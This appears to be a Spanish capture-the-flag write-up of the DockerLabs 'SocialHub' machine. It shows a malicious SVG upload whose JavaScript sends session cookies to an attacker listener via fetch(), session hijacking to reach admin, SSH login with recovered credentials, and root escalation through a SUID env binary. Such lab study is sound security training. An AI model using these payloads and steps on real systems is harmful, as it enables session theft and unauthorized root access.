# Laboratorio SocialHub - DockerLabs

![Vista general del laboratorio DockerLabs](images/lab.png)

## 1. Reconocimiento

Primero se identifican los servicios expuestos por la máquina objetivo. En este laboratorio se utiliza la dirección `172.17.0.2`.

### Escaneo de puertos

Se ejecuta un escaneo completo de puertos con detección de servicios y scripts predeterminados de Nmap:

```bash
nmap -p- -sS -sC -sV --min-rate 5000 -vvv -o evidencia/scan_19122026.txt -Pn 172.17.0.2
```

La salida muestra un servidor HTTP en el puerto `5000`:

```text
5000/tcp open  http    syn-ack ttl 64 Werkzeug httpd 3.0.1 (Python 3.11.18)
|_http-title: Bienvenido - SocialHub
| http-methods:
|_  Supported Methods: OPTIONS, GET, HEAD
|_http-server-header: Werkzeug/3.0.1 Python/3.11.18
```

También se puede identificar la tecnología utilizada con WhatWeb:

```bash
whatweb 172.17.0.2:5000
```

```text
http://172.17.0.2:5000 [200 OK]
Country[RESERVED][ZZ]
HTML5
HTTPServer[Werkzeug/3.0.1 Python/3.11.18]
IP[172.17.0.2]
Python[3.11.18]
Title[Bienvenido - SocialHub]
Werkzeug[3.0.1]
```

![Resultado del reconocimiento web](images/Screenshot_2026-12-20_00_03_42.png)

**Hallazgos principales:**

- Puerto `5000`: aplicación web basada en Flask/Werkzeug.
- Versión de Werkzeug: `3.0.1`.
- Versión de Python: `3.11.18`.
- Título de la aplicación: `Bienvenido - SocialHub`.

## 2. Preparación del payload

### Registro de un usuario de prueba

La aplicación permite registrar usuarios. Para analizar su funcionamiento se creó una cuenta de prueba:

```text
Usuario: testlocal
Correo: test@test.cualquiercosa
Contraseña: test123
```

![Registro del usuario de prueba](images/Screenshot_2026-12-20_09-47-50.png)

Durante la navegación se encuentra una sección que permite subir imágenes. Esta funcionalidad se prueba mediante un archivo SVG preparado con una carga JavaScript.

### Prueba inicial de ejecución JavaScript

Primero se utiliza un SVG que muestra una alerta al cargarlo. El objetivo de esta prueba es confirmar si el navegador ejecuta código JavaScript incluido en el archivo.

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN"
"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">

<svg
  version="1.1"
  baseProfile="full"
  xmlns="http://www.w3.org/2000/svg">

  <rect
    x="-75"
    y="-75"
    width="150"
    height="150"
    fill="rgb(238,91,43)"
  />

  <script type="text/javascript">
    alert("Funciona?");
  </script>
</svg>
```

La carga se realiza en el sistema donde se aloja el laboratorio. Si la alerta aparece al abrir o visualizar el SVG, se confirma que el archivo permite ejecución JavaScript.

![Carga del SVG de prueba](images/Screenshot_2026-12-20_09-50-56.png)

## 3. Captura de la cookie de sesión

### Comprobación de acceso a `document.cookie`

JavaScript puede leer las cookies disponibles para el contexto actual del navegador:

```javascript
const name = "name";
const value = "nameValue";

document.cookie =
  encodeURIComponent(name) + "=" + encodeURIComponent(value);

alert(document.cookie);
```

Para este laboratorio, la cookie debe enviarse a una máquina del atacante. La expresión `127.0.0.1` apunta a la máquina que carga el SVG, por lo que se sustituye por una dirección accesible desde la máquina objetivo.

Ejemplo:

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN"
"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">

<svg
  version="1.1"
  baseProfile="full"
  xmlns="http://www.w3.org/2000/svg">

  <rect
    x="-75"
    y="-75"
    width="150"
    height="150"
    fill="rgb(238,91,43)"
  />

  <script type="text/javascript">
    const cookie = encodeURIComponent(document.cookie);

    fetch("http://192.168.72.131:5555/?cdata=" + cookie);
  </script>
</svg>
```

![SVG preparado para enviar la cookie](images/Screenshot_2026-12-20_09-51-28.png)

### Configuración del listener

Primero se identifica la dirección IP local de Kali:

```bash
ifconfig
```

En este laboratorio, la interfaz `eth0` utiliza la dirección:

```text
192.168.72.131
```

Para recibir la petición se puede iniciar Netcat en el puerto `5555`:

```bash
nc -l -p 5555
```

También puede levantarse un servidor HTTP temporal para alojar archivos o capturar solicitudes:

```bash
python3 -m http.server 5555
```

![Listener preparado en Kali](images/Screenshot_2026-12-20_10-17-18.png)

### Recepción y reutilización de la sesión

Cuando otro usuario carga el SVG desde su navegador, se recibe una solicitud que incluye la cookie en el parámetro `cdata`:

```text
GET /?cdata=<TOKEN_REDACTADO> HTTP/1.1
Host: 192.168.72.131:5555
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36
Accept: */*
Origin: http://localhost:5000
Referer: http://localhost:5000/
```

![Cookie recibida por el listener](images/Screenshot_2026-12-20_10-26-22.png)

La cookie obtenida pertenece a una sesión distinta de la cuenta creada durante las pruebas. Al sustituir el valor de la cookie en el navegador y recargar la aplicación, se obtiene acceso como el usuario administrador.

![Acceso obtenido mediante la cookie de sesión](images/Screenshot_2026-12-20_10-26-22.png)

Como resultado de esta secuencia se recuperaron las siguientes credenciales:

| Campo | Valor |
|---|---|
| Usuario | `hijacking` |
| Contraseña | `cookiedelicious` |

## 4. Acceso por SSH

Con las credenciales obtenidas se establece una conexión SSH al puerto `22` de la máquina objetivo:

```bash
ssh hijacking@172.17.0.2
```

![Conexión SSH establecida](images/Screenshot_2026-12-20_10-29-51.png)

Una vez dentro del sistema, se revisan la identidad del usuario y sus privilegios:

```bash
whoami
id
sudo -l
```

![Información del usuario y privilegios disponibles](images/Screenshot_2026-12-20_10-45-56.png)

## 5. Escalada de privilegios

### Búsqueda de binarios SUID

Los binarios SUID se ejecutan con los privilegios del propietario del archivo. Cuando el propietario es `root`, un usuario sin privilegios puede ejecutar una acción con permisos elevados si el binario permite una interacción peligrosa.

El parámetro `-4000` no indica permisos de lectura, escritura y ejecución para el usuario. Indica que se buscan archivos con el bit SUID activado:

- `4000`: bit SUID.
- `4`: permisos especiales.
- `0`: permisos de propietario.
- `0`: permisos de grupo.
- `0`: permisos de otros.

Por ejemplo, un archivo con permisos `4755` representa el mismo bit SUID además de permisos de lectura, escritura y ejecución para el propietario (`7`) y de lectura y ejecución para el grupo y otros (`5`). Estos permisos no son equivalentes a los primeros cuatro dígitos usados por `find`, por lo que la búsqueda `-perm -4000` identifica archivos cuyo bit SUID está establecido.

Se buscan archivos con el bit SUID activado:

```bash
find / -perm -4000 2>/dev/null
```

Resultado parcial:

```text
/usr/bin/gpasswd
/usr/bin/chsh
/usr/bin/umount
/usr/bin/passwd
/usr/bin/env
/usr/bin/su
/usr/bin/mount
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/sudo
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

Entre estos binarios, `/usr/bin/env` ofrece una ruta conocida para iniciar otros ejecutables. Como está configurado con SUID, puede ejecutarse con privilegios elevados.

Consulta adicional de referencia:

- [GTFOBins: env](https://gtfobins.org/gtfobins/env/#shell)
- [Linux Privilege Escalation Cheatsheet](https://pentestmindmap.com/linux-privesc-cheatsheet-es#suid)

### Ejecución de una shell privilegiada

Primero se comprueba el comportamiento básico:

```bash
env /bin/sh
```

Para conservar los privilegios efectivos al iniciar la shell se utiliza:

```bash
env /bin/sh -p
```

![Ejecución de env con una shell](images/Screenshot_2026-12-20_10-58-31.png)

La ejecución puede realizarse también mediante la ruta completa:

```bash
/usr/bin/env /bin/sh -p
```

![Shell privilegiada obtenida mediante env](images/Screenshot_2026-12-20_10-49-29.png)

Una vez dentro de la shell, se pueden verificar los permisos obtenidos:

```bash
id
whoami
```

![Confirmación de la escalada de privilegios](images/Screenshot_2026-12-20_10-49-29_final.png)

## Conclusión

La explotación siguió esta secuencia:

```text
Reconocimiento
  -> Identificación de SocialHub en el puerto 5000
  -> Prueba de carga de archivos SVG
  -> Confirmación de ejecución JavaScript
  -> Captura de una cookie de sesión
  -> Acceso como administrador
  -> Obtención de credenciales SSH
  -> Identificación de /usr/bin/env con SUID
  -> Ejecución de una shell privilegiada
```
